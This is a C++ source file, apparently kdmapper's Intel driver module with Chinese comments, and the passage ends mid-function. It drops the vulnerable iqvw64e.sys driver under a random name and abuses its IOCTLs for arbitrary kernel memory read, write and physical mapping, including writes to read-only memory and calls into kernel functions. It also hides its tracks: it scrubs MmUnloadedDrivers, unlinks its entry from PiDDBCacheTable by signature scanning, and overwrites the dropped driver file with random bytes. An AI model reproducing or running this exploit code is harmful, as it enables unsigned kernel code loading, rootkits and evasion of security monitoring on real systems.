#include "intel_driver.hpp"
#include <Windows.h>
#include <string>
#include <fstream>
#include <time.h>

#include "utils.hpp"
#include "intel_driver_resource.hpp"
#include "service.hpp"
#include "nt.hpp"
#include "portable_executable.hpp"

/**
 * @brief 内存复制缓冲区结构
 * 
 * 用于与漏洞驱动通信的内存复制请求
 */
typedef struct _COPY_MEMORY_BUFFER_INFO
{
	uint64_t case_number;      ///< 情况编号
	uint64_t reserved;         ///< 保留字段
	uint64_t source;           ///< 源地址
	uint64_t destination;      ///< 目标地址
	uint64_t length;           ///< 复制长度
}COPY_MEMORY_BUFFER_INFO, * PCOPY_MEMORY_BUFFER_INFO;

/**
 * @brief 内存填充缓冲区结构
 * 
 * 用于与漏洞驱动通信的内存填充请求
 */
typedef struct _FILL_MEMORY_BUFFER_INFO
{
	uint64_t case_number;      ///< 情况编号
	uint64_t reserved1;        ///< 保留字段1
	uint32_t value;            ///< 填充值
	uint32_t reserved2;        ///< 保留字段2
	uint64_t destination;      ///< 目标地址
	uint64_t length;           ///< 填充长度
}FILL_MEMORY_BUFFER_INFO, * PFILL_MEMORY_BUFFER_INFO;

/**
 * @brief 获取物理地址缓冲区结构
 * 
 * 用于与漏洞驱动通信的地址转换请求
 */
typedef struct _GET_PHYS_ADDRESS_BUFFER_INFO
{
	uint64_t case_number;              ///< 情况编号
	uint64_t reserved;                ///< 保留字段
	uint64_t return_physical_address; ///< 返回的物理地址
	uint64_t address_to_translate;   ///< 要转换的虚拟地址
}GET_PHYS_ADDRESS_BUFFER_INFO, * PGET_PHYS_ADDRESS_BUFFER_INFO;

/**
 * @brief 映射IO空间缓冲区结构
 * 
 * 用于与漏洞驱动通信的IO空间映射请求
 */
typedef struct _MAP_IO_SPACE_BUFFER_INFO
{
	uint64_t case_number;              ///< 情况编号
	uint64_t reserved;                ///< 保留字段
	uint64_t return_value;            ///< 返回值
	uint64_t return_virtual_address;  ///< 返回的虚拟地址
	uint64_t physical_address_to_map; ///< 要映射的物理地址
	uint32_t size;                    ///< 映射大小
}MAP_IO_SPACE_BUFFER_INFO, * PMAP_IO_SPACE_BUFFER_INFO;

/**
 * @brief 取消IO空间映射缓冲区结构
 * 
 * 用于与漏洞驱动通信的取消映射请求
 */
typedef struct _UNMAP_IO_SPACE_BUFFER_INFO
{
	uint64_t case_number;      ///< 情况编号
	uint64_t reserved1;        ///< 保留字段1
	uint64_t reserved2;        ///< 保留字段2
	uint64_t virt_address;     ///< 虚拟地址
	uint64_t reserved3;        ///< 保留字段3
	uint32_t number_of_bytes;  ///< 字节数
}UNMAP_IO_SPACE_BUFFER_INFO, * PUNMAP_IO_SPACE_BUFFER_INFO;

/// 缓存的驱动名称
static std::string cachedDriverName = "";

/**
 * @brief 获取随机驱动名称
 * 
 * 生成随机驱动服务名称，用于注册服务
 * 
 * @return std::wstring 驱动名称
 */
std::wstring intel_driver::GetDriverNameW() {
	if (cachedDriverName.empty()) {
		char buffer[100]{};
		static const char alphanum[] =
			"abcdefghijklmnopqrstuvwxyz"
			"ABCDEFGHIJKLMNOPQRSTUVWXYZ";
		int len = rand() % 20 + 10;
		for (int i = 0; i < len; ++i)
			buffer[i] = alphanum[rand() % (sizeof(alphanum) - 1)];
		cachedDriverName = buffer;
	}

	std::wstring name(cachedDriverName.begin(), cachedDriverName.end());
	return name;
}

/**
 * @brief 获取驱动文件路径
 * 
 * 获取驱动文件的完整路径(在临时目录中)
 * 
 * @return std::wstring 驱动文件路径
 */
std::wstring intel_driver::GetDriverPath() {
	std::wstring temp = utils::GetFullTempPath();
	if (temp.empty()) {
		return L"";
	}
	return temp + L"\\" + GetDriverNameW();
}

/**
 * @brief 检查驱动是否正在运行
 * 
 * 检查漏洞驱动是否已经被加载
 * 
 * @return true 驱动已加载
 * @return false 驱动未加载
 */
bool intel_driver::IsRunning() {
	const HANDLE file_handle = CreateFileW(L"\\\\.\\Nal", FILE_ANY_ACCESS, 0, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
	if (file_handle != nullptr && file_handle != INVALID_HANDLE_VALUE)
	{
		CloseHandle(file_handle);
		return true;
	}
	return false;
}

/**
 * @brief 获取调试特权
 * 
 * 启用当前进程的SeDebugPrivilege特权
 * 
 * @return NTSTATUS 操作状态
 */
NTSTATUS intel_driver::AcquireDebugPrivilege() {
	HMODULE ntdll = GetModuleHandleA("ntdll.dll");
	if (ntdll == NULL) {
		return STATUS_UNSUCCESSFUL;
	}

	ULONG SE_DEBUG_PRIVILEGE = 20UL;
	BOOLEAN SeDebugWasEnabled;
	NTSTATUS Status = nt::RtlAdjustPrivilege(SE_DEBUG_PRIVILEGE, TRUE, FALSE, &SeDebugWasEnabled);
	if (!NT_SUCCESS(Status)) {
		kdmLog(L"[-] 获取SE_DEBUG_PRIVILEGE失败" << std::endl);
	}
	return Status;
}

/**
 * @brief 加载漏洞驱动
 * 
 * 执行完整的驱动加载流程
 * 
 * @return HANDLE 设备句柄，失败返回INVALID_HANDLE_VALUE
 */
HANDLE intel_driver::Load() {
	srand((unsigned)time(NULL) * GetCurrentThreadId());

	if (intel_driver::IsRunning()) {
		kdmLog(L"[-] \\Device\\Nal 已被占用。" << std::endl);
		kdmLog(L"[-] 这意味着已有intel驱动加载或另一个kdmapper实例正在运行" << std::endl);
		return INVALID_HANDLE_VALUE;
	}

	kdmLog(L"[<] 正在加载漏洞驱动，名称: " << GetDriverNameW() << std::endl);

	std::wstring driver_path = GetDriverPath();
	if (driver_path.empty()) {
		kdmLog(L"[-] 无法找到临时文件夹" << std::endl);
		return INVALID_HANDLE_VALUE;
	}

	_wremove(driver_path.c_str());

	if (!utils::CreateFileFromMemory(driver_path, reinterpret_cast<const char*>(intel_driver_resource::driver), sizeof(intel_driver_resource::driver))) {
		kdmLog(L"[-] 创建漏洞驱动文件失败" << std::endl);
		return INVALID_HANDLE_VALUE;
	}

	auto status = AcquireDebugPrivilege();
	if (!NT_SUCCESS(status)) {
		kdmLog(L"[-] 获取SeDebugPrivilege失败" << std::endl);
		_wremove(driver_path.c_str());
		return INVALID_HANDLE_VALUE;
	}

	status = service::RegisterAndStart(driver_path, GetDriverNameW());
	if (!NT_SUCCESS(status)) {
		kdmLog(L"[-] 注册并启动漏洞驱动服务失败" << std::endl);
		_wremove(driver_path.c_str());
		return INVALID_HANDLE_VALUE;
	}

	HANDLE hDevice = CreateFileW(L"\\\\.\\Nal", GENERIC_READ | GENERIC_WRITE, 0, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);

	if (!hDevice || hDevice == INVALID_HANDLE_VALUE)
	{
		kdmLog(L"[-] 加载驱动iqvw64e.sys失败" << std::endl);
		service::StopAndRemove(GetDriverNameW());
		_wremove(driver_path.c_str());
		return INVALID_HANDLE_VALUE;
	}

	return hDevice;
}

/**
 * @brief 卸载漏洞驱动
 * 
 * 执行完整的驱动卸载流程
 * 
 * @param device_handle 设备句柄
 * @return true 卸载成功
 * @return false 卸载失败
 */
bool intel_driver::Unload(HANDLE device_handle) {
	kdmLog(L"[<] 正在卸载漏洞驱动" << std::endl);

	if (device_handle && device_handle != INVALID_HANDLE_VALUE) {
		CloseHandle(device_handle);
	}

	auto status = service::StopAndRemove(GetDriverNameW());
	if (!NT_SUCCESS(status)) {
		kdmLog(L"[-] 停止并移除服务失败" << std::endl);
	}

	std::wstring driver_path = GetDriverPath();

	std::ofstream file_ofstream(driver_path.c_str(), std::ios_base::out | std::ios_base::binary);
	if (file_ofstream.is_open()) {
		int newFileLen = sizeof(intel_driver_resource::driver) + (((long long)rand() * (long long)rand()) % 2000000 + 1000);
		BYTE* randomData = new BYTE[newFileLen];
		for (size_t i = 0; i < newFileLen; i++) {
			randomData[i] = (BYTE)(rand() % 255);
		}
		file_ofstream.write((char*)randomData, newFileLen);
		file_ofstream.close();
		delete[] randomData;
		kdmLog(L"[+] 漏洞驱动数据已销毁" << std::endl);
	}

	_wremove(driver_path.c_str());

	return true;
}

/**
 * @brief 内核内存复制
 * 
 * 在内核内存空间中复制数据
 */
bool intel_driver::MemCopy(HANDLE device_handle, uint64_t destination, uint64_t source, uint64_t size) {
	if (!destination || !source || !size)
		return false;

	COPY_MEMORY_BUFFER_INFO copy_memory_buffer = { 0 };

	copy_memory_buffer.case_number = 0x33;
	copy_memory_buffer.source = source;
	copy_memory_buffer.destination = destination;
	copy_memory_buffer.length = size;

	DWORD bytes_returned = 0;
	return DeviceIoControl(device_handle, ioctl1, &copy_memory_buffer, sizeof(copy_memory_buffer), nullptr, 0, &bytes_returned, nullptr);
}

/**
 * @brief 内核内存填充
 * 
 * 用指定值填充内核内存区域
 */
bool intel_driver::SetMemory(HANDLE device_handle, uint64_t address, uint32_t value, uint64_t size) {
	if (!address || !size)
		return false;

	FILL_MEMORY_BUFFER_INFO fill_memory_buffer = { 0 };

	fill_memory_buffer.case_number = 0x30;
	fill_memory_buffer.destination = address;
	fill_memory_buffer.value = value;
	fill_memory_buffer.length = size;

	DWORD bytes_returned = 0;
	return DeviceIoControl(device_handle, ioctl1, &fill_memory_buffer, sizeof(fill_memory_buffer), nullptr, 0, &bytes_returned, nullptr);
}

/**
 * @brief 获取物理地址
 * 
 * 将虚拟地址转换为物理地址
 */
bool intel_driver::GetPhysicalAddress(HANDLE device_handle, uint64_t address, uint64_t* out_physical_address) {
	if (!address)
		return false;

	GET_PHYS_ADDRESS_BUFFER_INFO get_phys_address_buffer = { 0 };

	get_phys_address_buffer.case_number = 0x25;
	get_phys_address_buffer.address_to_translate = address;

	DWORD bytes_returned = 0;

	if (!DeviceIoControl(device_handle, ioctl1, &get_phys_address_buffer, sizeof(get_phys_address_buffer), nullptr, 0, &bytes_returned, nullptr))
		return false;

	*out_physical_address = get_phys_address_buffer.return_physical_address;
	return true;
}

/**
 * @brief 映射IO空间
 * 
 * 将物理内存映射到虚拟地址空间
 */
uint64_t intel_driver::MapIoSpace(HANDLE device_handle, uint64_t physical_address, uint32_t size) {
	if (!physical_address || !size)
		return 0;

	MAP_IO_SPACE_BUFFER_INFO map_io_space_buffer = { 0 };

	map_io_space_buffer.case_number = 0x19;
	map_io_space_buffer.physical_address_to_map = physical_address;
	map_io_space_buffer.size = size;

	DWORD bytes_returned = 0;

	if (!DeviceIoControl(device_handle, ioctl1, &map_io_space_buffer, sizeof(map_io_space_buffer), nullptr, 0, &bytes_returned, nullptr))
		return 0;

	return map_io_space_buffer.return_virtual_address;
}

/**
 * @brief 取消IO空间映射
 * 
 * 取消之前的IO空间映射
 */
bool intel_driver::UnmapIoSpace(HANDLE device_handle, uint64_t address, uint32_t size) {
	if (!address || !size)
		return false;

	UNMAP_IO_SPACE_BUFFER_INFO unmap_io_space_buffer = { 0 };

	unmap_io_space_buffer.case_number = 0x1A;
	unmap_io_space_buffer.virt_address = address;
	unmap_io_space_buffer.number_of_bytes = size;

	DWORD bytes_returned = 0;

	return DeviceIoControl(device_handle, ioctl1, &unmap_io_space_buffer, sizeof(unmap_io_space_buffer), nullptr, 0, &bytes_returned, nullptr);
}

/**
 * @brief 读取内核内存
 * 
 * 从内核地址空间读取数据到用户缓冲区
 */
bool intel_driver::ReadMemory(HANDLE device_handle, uint64_t address, void* buffer, uint64_t size) {
	return MemCopy(device_handle, reinterpret_cast<uint64_t>(buffer), address, size);
}

/**
 * @brief 写入内核内存
 * 
 * 将用户缓冲区数据写入内核地址空间
 */
bool intel_driver::WriteMemory(HANDLE device_handle, uint64_t address, void* buffer, uint64_t size) {
	return MemCopy(device_handle, address, reinterpret_cast<uint64_t>(buffer), size);
}

/**
 * @brief 写入只读内存
 * 
 * 绕过写保护向只读内核内存写入数据
 */
bool intel_driver::WriteToReadOnlyMemory(HANDLE device_handle, uint64_t address, void* buffer, uint32_t size) {
	if (!address || !buffer || !size)
		return false;

	uint64_t physical_address = 0;

	if (!GetPhysicalAddress(device_handle, address, &physical_address)) {
		kdmLog(L"[-] 转换虚拟地址失败 0x" << reinterpret_cast<void*>(address) << std::endl);
		return false;
	}

	const uint64_t mapped_physical_memory = MapIoSpace(device_handle, physical_address, size);

	if (!mapped_physical_memory) {
		kdmLog(L"[-] 映射IO空间失败 0x" << reinterpret_cast<void*>(physical_address) << std::endl);
		return false;
	}

	bool result = WriteMemory(device_handle, mapped_physical_memory, buffer, size);

	UnmapIoSpace(device_handle, mapped_physical_memory, size);

	return result;
}

/**
 * @brief 分配内核内存池
 * 
 * 从内核池分配内存
 */
uint64_t intel_driver::AllocatePool(HANDLE device_handle, nt::POOL_TYPE pool_type, uint64_t size) {
	if (!size)
		return 0;

	uint64_t kernel_ExAllocatePool = GetKernelModuleExport(device_handle, utils::GetKernelModuleAddress("ntoskrnl.exe"), "ExAllocatePoolWithTag");

	if (!kernel_ExAllocatePool) {
		kdmLog(L"[!] 查找ExAllocatePoolWithTag失败" << std::endl);
		return 0;
	}

	uint64_t allocated_pool = 0;

	if (!CallKernelFunction(device_handle, &allocated_pool, kernel_ExAllocatePool, pool_type, size, 'BwtE'))
		return 0;

	return allocated_pool;
}

/**
 * @brief 释放内核内存池
 * 
 * 释放之前分配的内核内存
 */
bool intel_driver::FreePool(HANDLE device_handle, uint64_t address) {
	if (!address)
		return false;

	uint64_t kernel_ExFreePool = GetKernelModuleExport(device_handle, utils::GetKernelModuleAddress("ntoskrnl.exe"), "ExFreePool");

	if (!kernel_ExFreePool) {
		kdmLog(L"[!] 查找ExFreePool失败" << std::endl);
		return false;
	}

	return CallKernelFunction<void>(device_handle, nullptr, kernel_ExFreePool, address);
}

/**
 * @brief 获取内核模块导出函数地址
 * 
 * 解析内核模块的导出表获取函数地址
 */
uint64_t intel_driver::GetKernelModuleExport(HANDLE device_handle, uint64_t kernel_module_base, const std::string& function_name) {
	if (!kernel_module_base)
		return 0;

	IMAGE_DOS_HEADER dos_header = { 0 };
	IMAGE_NT_HEADERS64 nt_headers = { 0 };

	if (!ReadMemory(device_handle, kernel_module_base, &dos_header, sizeof(dos_header)) || dos_header.e_magic != IMAGE_DOS_SIGNATURE ||
		!ReadMemory(device_handle, kernel_module_base + dos_header.e_lfanew, &nt_headers, sizeof(nt_headers)) || nt_headers.Signature != IMAGE_NT_SIGNATURE)
		return 0;

	const auto export_base = nt_headers.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
	const auto export_base_size = nt_headers.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].Size;

	if (!export_base || !export_base_size)
		return 0;

	const auto export_data = reinterpret_cast<PIMAGE_EXPORT_DIRECTORY>(VirtualAlloc(nullptr, export_base_size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE));

	if (!ReadMemory(device_handle, kernel_module_base + export_base, export_data, export_base_size))
	{
		VirtualFree(export_data, 0, MEM_RELEASE);
		return 0;
	}

	const auto delta = reinterpret_cast<uint64_t>(export_data) - export_base;

	const auto name_table = reinterpret_cast<uint32_t*>(export_data->AddressOfNames + delta);
	const auto ordinal_table = reinterpret_cast<uint16_t*>(export_data->AddressOfNameOrdinals + delta);
	const auto function_table = reinterpret_cast<uint32_t*>(export_data->AddressOfFunctions + delta);

	for (auto i = 0u; i < export_data->NumberOfNames; ++i) {
		const std::string current_function_name = std::string(reinterpret_cast<char*>(name_table[i] + delta));

		if (!_stricmp(current_function_name.c_str(), function_name.c_str())) {
			const auto function_ordinal = ordinal_table[i];
			if (function_table[function_ordinal] <= 0x1000) {
				VirtualFree(export_data, 0, MEM_RELEASE);
				return 0;
			}
			const auto function_address = kernel_module_base + function_table[function_ordinal];

			if (function_address >= kernel_module_base + export_base && function_address <= kernel_module_base + export_base + export_base_size) {
				VirtualFree(export_data, 0, MEM_RELEASE);
				return 0;
			}

			VirtualFree(export_data, 0, MEM_RELEASE);
			return function_address;
		}
	}

	VirtualFree(export_data, 0, MEM_RELEASE);
	return 0;
}

/**
 * @brief 解析相对地址
 * 
 * 从指令中解析RIP相对地址
 */
PVOID intel_driver::ResolveRelativeAddress(_In_ PVOID Instruction, _In_ ULONG OffsetOffset, _In_ ULONG InstructionSize) {
	ULONG_PTR Instr = (ULONG_PTR)Instruction;
	LONG RipOffset = 0;
	memcpy(&RipOffset, (PVOID)(Instr + OffsetOffset), sizeof(LONG));
	PVOID ResolvedAddr = (PVOID)(Instr + InstructionSize + RipOffset);
	return ResolvedAddr;
}

/**
 * @brief 独占获取资源锁
 * 
 * 调用内核的ExAcquireResourceExclusiveLite函数
 */
bool intel_driver::ExAcquireResourceExclusiveLite(HANDLE device_handle, PVOID Resource, BOOLEAN wait) {
	if (!Resource)
		return false;

	uint64_t kernel_ExAcquireResourceExclusiveLite = GetKernelModuleExport(device_handle, utils::GetKernelModuleAddress("ntoskrnl.exe"), "ExAcquireResourceExclusiveLite");

	if (!kernel_ExAcquireResourceExclusiveLite) {
		kdmLog(L"[!] 查找ExAcquireResourceExclusiveLite失败" << std::endl);
		return false;
	}

	BOOLEAN out;
	return (CallKernelFunction(device_handle, &out, kernel_ExAcquireResourceExclusiveLite, Resource, wait) && out);
}

/**
 * @brief 释放资源锁
 * 
 * 调用内核的ExReleaseResourceLite函数
 */
bool intel_driver::ExReleaseResourceLite(HANDLE device_handle, PVOID Resource) {
	if (!Resource)
		return false;

	uint64_t kernel_ExReleaseResourceLite = GetKernelModuleExport(device_handle, utils::GetKernelModuleAddress("ntoskrnl.exe"), "ExReleaseResourceLite");

	if (!kernel_ExReleaseResourceLite) {
		kdmLog(L"[!] 查找ExReleaseResourceLite失败" << std::endl);
		return false;
	}

	return CallKernelFunction<void>(device_handle, nullptr, kernel_ExReleaseResourceLite, Resource);
}

/**
 * @brief 从AVL表中删除元素
 * 
 * 调用内核的RtlDeleteElementGenericTableAvl函数
 */
BOOLEAN intel_driver::RtlDeleteElementGenericTableAvl(HANDLE device_handle, PVOID Table, PVOID Buffer) {
	if (!Table)
		return false;

	uint64_t kernel_RtlDeleteElementGenericTableAvl = GetKernelModuleExport(device_handle, utils::GetKernelModuleAddress("ntoskrnl.exe"), "RtlDeleteElementGenericTableAvl");

	if (!kernel_RtlDeleteElementGenericTableAvl) {
		kdmLog(L"[!] 查找RtlDeleteElementGenericTableAvl失败" << std::endl);
		return false;
	}

	bool out;
	return (CallKernelFunction(device_handle, &out, kernel_RtlDeleteElementGenericTableAvl, Table, Buffer) && out);
}

/**
 * @brief 在AVL表中查找元素
 * 
 * 调用内核的RtlLookupElementGenericTableAvl函数
 */
PVOID intel_driver::RtlLookupElementGenericTableAvl(HANDLE device_handle, nt::PRTL_AVL_TABLE Table, PVOID Buffer) {
	if (!Table)
		return nullptr;

	uint64_t kernel_RtlLookupElementGenericTableAvl = GetKernelModuleExport(device_handle, utils::GetKernelModuleAddress("ntoskrnl.exe"), "RtlLookupElementGenericTableAvl");

	if (!kernel_RtlLookupElementGenericTableAvl) {
		kdmLog(L"[!] 查找RtlLookupElementGenericTableAvl失败" << std::endl);
		return nullptr;
	}

	PVOID out;
	if (!CallKernelFunction(device_handle, &out, kernel_RtlLookupElementGenericTableAvl, Table, Buffer))
		return nullptr;

	return out;
}

/**
 * @brief 在PiDDB缓存表中查找条目
 * 
 * 根据时间戳和驱动名在PiDDBCacheTable中查找条目
 */
nt::PiDDBCacheEntry* intel_driver::LookupEntry(HANDLE device_handle, nt::PRTL_AVL_TABLE PiDDBCacheTable, ULONG timestamp, const wchar_t* name) {
	nt::PiDDBCacheEntry localentry{};
	localentry.TimeDateStamp = timestamp;
	localentry.DriverName.Buffer = (PWSTR)name;
	localentry.DriverName.Length = (USHORT)(wcslen(name) * 2);
	localentry.DriverName.MaximumLength = localentry.DriverName.Length + 2;

	return (nt::PiDDBCacheEntry*)RtlLookupElementGenericTableAvl(device_handle, PiDDBCacheTable, (PVOID)&localentry);
}

/**
 * @brief 在内核中搜索特征码
 * 
 * 在指定内核内存范围内搜索特征码模式
 */
uintptr_t intel_driver::FindPatternAtKernel(HANDLE device_handle, uintptr_t dwAddress, uintptr_t dwLen, BYTE* bMask, const char* szMask) {
	if (!dwAddress) {
		kdmLog(L"[-] 无模块地址用于特征码搜索" << std::endl);
		return 0;
	}

	if (dwLen > 1024 * 1024 * 1024) {
		kdmLog(L"[-] 无法搜索特征码，节区过大" << std::endl);
		return 0;
	}

	auto sectionData = std::make_unique<BYTE[]>(dwLen);
	if (!ReadMemory(device_handle, dwAddress, sectionData.get(), dwLen)) {
		kdmLog(L"[-] FindPatternAtKernel读取失败" << std::endl);
		return 0;
	}

	auto result = utils::FindPattern((uintptr_t)sectionData.get(), dwLen, bMask, szMask);

	if (result <= 0) {
		return 0;
	}
	result = dwAddress - (uintptr_t)sectionData.get() + result;
	return result;
}

/**
 * @brief 在内核中查找节区
 * 
 * 在内核模块中查找指定名称的节区
 */
uintptr_t intel_driver::FindSectionAtKernel(HANDLE device_handle, const char* sectionName, uintptr_t modulePtr, PULONG size) {
	if (!modulePtr)
		return 0;
	BYTE headers[0x1000];
	if (!ReadMemory(device_handle, modulePtr, headers, 0x1000)) {
		kdmLog(L"[-] 无法读取模块头" << std::endl);
		return 0;
	}
	ULONG sectionSize = 0;
	uintptr_t section = (uintptr_t)utils::FindSection(sectionName, (uintptr_t)headers, &sectionSize);
	if (!section || !sectionSize) {
		kdmLog(L"[-] 无法找到节区" << std::endl);
		return 0;
	}
	if (size)
		*size = sectionSize;
	return section - (uintptr_t)headers + modulePtr;
}

/**
 * @brief 在内核节区中搜索特征码
 * 
 * 在指定内核模块节区中搜索特征码模式
 */
uintptr_t intel_driver::FindPatternInSectionAtKernel(HANDLE device_handle, const char* sectionName, uintptr_t modulePtr, BYTE* bMask, const char* szMask) {
	ULONG sectionSize = 0;
	uintptr_t section = FindSectionAtKernel(device_handle, sectionName, modulePtr, &sectionSize);
	return FindPatternAtKernel(device_handle, section, sectionSize, bMask, szMask);
}

/**
 * @brief 清理已卸载驱动列表
 * 
 * 从内核的MmUnloadedDrivers中删除驱动记录
 */
bool intel_driver::ClearMmUnloadedDrivers(HANDLE device_handle) {
	ULONG buffer_size = 0;
	void* buffer = nullptr;

	NTSTATUS status = NtQuerySystemInformation(static_cast<SYSTEM_INFORMATION_CLASS>(nt::SystemExtendedHandleInformation), buffer, buffer_size, &buffer_size);

	while (status == STATUS_INFO_LENGTH_MISMATCH)
	{
		if (buffer != nullptr)
			VirtualFree(buffer, 0, MEM_RELEASE);

		buffer = VirtualAlloc(nullptr, buffer_size, MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE);
		status = NtQuerySystemInformation(static_cast<SYSTEM_INFORMATION_CLASS>(nt::SystemExtendedHandleInformation), buffer, buffer_size, &buffer_size);
	}

	if (!NT_SUCCESS(status) || buffer == nullptr)
	{
		if (buffer != nullptr)
			VirtualFree(buffer, 0, MEM_RELEASE);
		return false;
	}

	uint64_t object = 0;

	auto system_handle_inforamtion = static_cast<nt::PSYSTEM_HANDLE_INFORMATION_EX>(buffer);

	for (auto i = 0u; i < system_handle_inforamtion->HandleCount; ++i)
	{
		const nt::SYSTEM_HANDLE current_system_handle = system_handle_inforamtion->Handles[i];

		if (current_system_handle.UniqueProcessId != reinterpret_cast<HANDLE>(static_cast<uint64_t>(GetCurrentProcessId())))
			continue;

		if (current_system_handle.HandleValue == device_handle)
		{
			object = reinterpret_cast<uint64_t>(current_system_handle.Object);
			break;
		}
	}

	VirtualFree(buffer, 0, MEM_RELEASE);

	if (!object)
		return false;

	uint64_t device_object = 0;
	if (!ReadMemory(device_handle, object + 0x8, &device_object, sizeof(device_object)) || !device_object) {
		kdmLog(L"[!] 查找device_object失败" << std::endl);
		return false;
	}

	uint64_t driver_object = 0;
	if (!ReadMemory(device_handle, device_object + 0x8, &driver_object, sizeof(driver_object)) || !driver_object) {
		kdmLog(L"[!] 查找driver_object失败" << std::endl);
		return false;
	}

	uint64_t driver_section = 0;
	if (!ReadMemory(device_handle, driver_object + 0x28, &driver_section, sizeof(driver_section)) || !driver_section) {
		kdmLog(L"[!] 查找driver_section失败" << std::endl);
		return false;
	}

	UNICODE_STRING us_driver_base_dll_name = { 0 };
	if (!ReadMemory(device_handle, driver_section + 0x58, &us_driver_base_dll_name, sizeof(us_driver_base_dll_name)) || us_driver_base_dll_name.Length == 0) {
		kdmLog(L"[!] 查找驱动名称失败" << std::endl);
		return false;
	}

	auto unloadedName = std::make_unique<wchar_t[]>((ULONG64)us_driver_base_dll_name.Length / 2ULL + 1ULL);
	if (!ReadMemory(device_handle, (uintptr_t)us_driver_base_dll_name.Buffer, unloadedName.get(), us_driver_base_dll_name.Length)) {
		kdmLog(L"[!] 读取驱动名称失败" << std::endl);
		return false;
	}

	us_driver_base_dll_name.Length = 0;

	if (!WriteMemory(device_handle, driver_section + 0x58, &us_driver_base_dll_name, sizeof(us_driver_base_dll_name))) {
		kdmLog(L"[!] 写入驱动名称长度失败" << std::endl);
		return false;
	}

	kdmLog(L"[+] MmUnloadedDrivers已清理: " << unloadedName << std::endl);
	return true;
}

/**
 * @brief 清理PiDDB缓存表
 * 
 * 从内核的PiDDBCacheTable中删除驱动记录
 */
bool intel_driver::ClearPiDDBCacheTable(HANDLE device_handle) {
	uint64_t ntoskrnlAddr = utils::GetKernelModuleAddress("ntoskrnl.exe");
	
	auto PiDDBLockPtr = FindPatternInSectionAtKernel(device_handle, "PAGE", ntoskrnlAddr, (PUCHAR)"\x8B\xD8\x85\xC0\x0F\x88\x00\x00\x00\x00\x65\x48\x8B\x04\x25\x00\x00\x00\x00\x66\xFF\x88\x00\x00\x00\x00\xB2\x01\x48\x8D\x0D\x00\x00\x00\x00\xE8\x00\x00\x00\x00\x4C\x8B\x00\x24", "xxxxxx????xxxxx????xxx????xxxxx????x????xx?x");
	auto PiDDBCacheTablePtr = FindPatternInSectionAtKernel(device_handle, "PAGE", ntoskrnlAddr, (PUCHAR)"\x66\x03\xD2\x48\x8D\x0D", "xxxxxx");

	if (!PiDDBLockPtr) {
		PiDDBLockPtr = FindPatternInSectionAtKernel(device_handle, "PAGE", ntoskrnlAddr, (PUCHAR)"\x48\x8B\x0D\x00\x00\x00\x00\x48\x85\xC9\x0F\x85\x00\x00\x00\x00\x48\x8D\x0D\x00\x00\x00\x00\xE8\x00\x00\x00\x00\xE8", "xxx????xxxxx????xxx????x????x");
		if (PiDDBLockPtr) {
			PiDDBLockPtr += 16;
		}
	}
	else {
		PiDDBLockPtr += 28;
	}

	if (!PiDDBCacheTablePtr) {
		PiDDBCacheTablePtr = FindPatternInSectionAtKernel(device_handle, "PAGE", ntoskrnlAddr, (PUCHAR)"\x48\x8B\xF9\x33\xC0\x48\x8D\x0D", "xxxxxxxx");
		if (PiDDBCacheTablePtr) {
			PiDDBCacheTablePtr += 2;
		}
	}

	if (!PiDDBLockPtr || !PiDDBCacheTablePtr) {
		kdmLog(L"[-] 查找PiDDB特征码失败" << std::endl);
		return false;
	}

	kdmLog(L"[+] PiDDBLock地址 0x" << std::hex << PiDDBLockPtr << std::endl);
	kdmLog(L"[+] PiDDBCacheTable地址 0x" << std::hex << PiDDBCacheTablePtr << std::endl);

	PVOID PiDDBLock = ResolveRelativeAddress((PVOID)PiDDBLockPtr, 3, 7);
	nt::PRTL_AVL_TABLE PiDDBCacheTable = (nt::PRTL_AVL_TABLE)ResolveRelativeAddress((PVOID)PiDDBCacheTablePtr, 6, 10);

	if (!ExAcquireResourceExclusiveLite(device_handle, PiDDBLock, true)) {
		kdmLog(L"[-] 无法锁定PiDDBCacheTable" << std::endl);
		return false;
	}
	kdmLog(L"[+] PiDDBLock已锁定" << std::endl);

	auto n = GetDriverNameW();
	auto timestamp = portable_executable::GetNtHeaders((void*)intel_driver_resource::driver)->FileHeader.TimeDateStamp;

	nt::PiDDBCacheEntry* pFoundEntry = (nt::PiDDBCacheEntry*)LookupEntry(device_handle, PiDDBCacheTable, timestamp, n.c_str());
	if (pFoundEntry == nullptr) {
		kdmLog(L"[-] 在缓存中未找到" << std::endl);
		ExReleaseResourceLite(device_handle, PiDDBLock);
		return false;
	}

	PLIST_ENTRY prev;
	if (!ReadMemory(device_handle, (uintptr_t)pFoundEntry + (offsetof(struct nt::_PiDDBCacheEntry, List.Blink)), &prev, sizeof(_LIST_ENTRY*))) {
		kdmLog(L"[-] 无法获取前一节点" << std::endl);
		ExReleaseResourceLite(device_handle, PiDDBLock);
		return false;
	}
	PLIST_ENTRY next;
	if (!ReadMemory(device_handle, (uintptr_t)pFoundEntry + (offsetof(struct nt::_PiDDBCacheEntry, List.Flink)), &next, sizeof(_LIST_ENTRY*))) {
		kdmLog(L"[-] 无法获取下一节点" << std::endl);
		ExReleaseResourceLite(device_handle, PiDDBLock);
		return false;
	}

	kdmLog(L"[+] 找到表项 = 0x" << std::hex << pFoundEntry << std::endl);

	if (!WriteMemory(device_handle, (uintptr_t)prev + (offsetof(struct _LIST_ENTRY, Flink)), &next, sizeof(_LIST_ENTRY*))) {
		kdmLog(L"[-] 无法设置下一节点" << std::endl);
		ExReleaseResourceLite(device_handle, PiDDBLock);
		return false;
	}
	if (!WriteMemory(device_handle, (uintptr_t)next + (offsetof(struct _LIST_ENTRY, Blink)), &prev, sizeof(_LIST_ENTRY*))) {
		kdmLog(L"[-] 无法设置前一节点" << std::endl);
		ExReleaseResourceLite(device_handle, PiDDBLock);
		return false;
	}

	if (!RtlDeleteElementGenericTableAvl(device_handle, PiDDBCacheTable, pFoundEntry)) {
		kdmLog(L"[-] 无法从PiDDBCacheTable删除" << std::endl);
		ExReleaseResourceLite(device_handle, PiDDBLock);
		return false;
	}

	ULONG cacheDeleteCount = 0;
	ReadMemory(device_handle, (uintptr_t)PiDDBCacheTable + (offsetof(struct nt::_RTL_AVL_TABLE, DeleteCount)), &cacheDeleteCount, sizeof(ULONG));
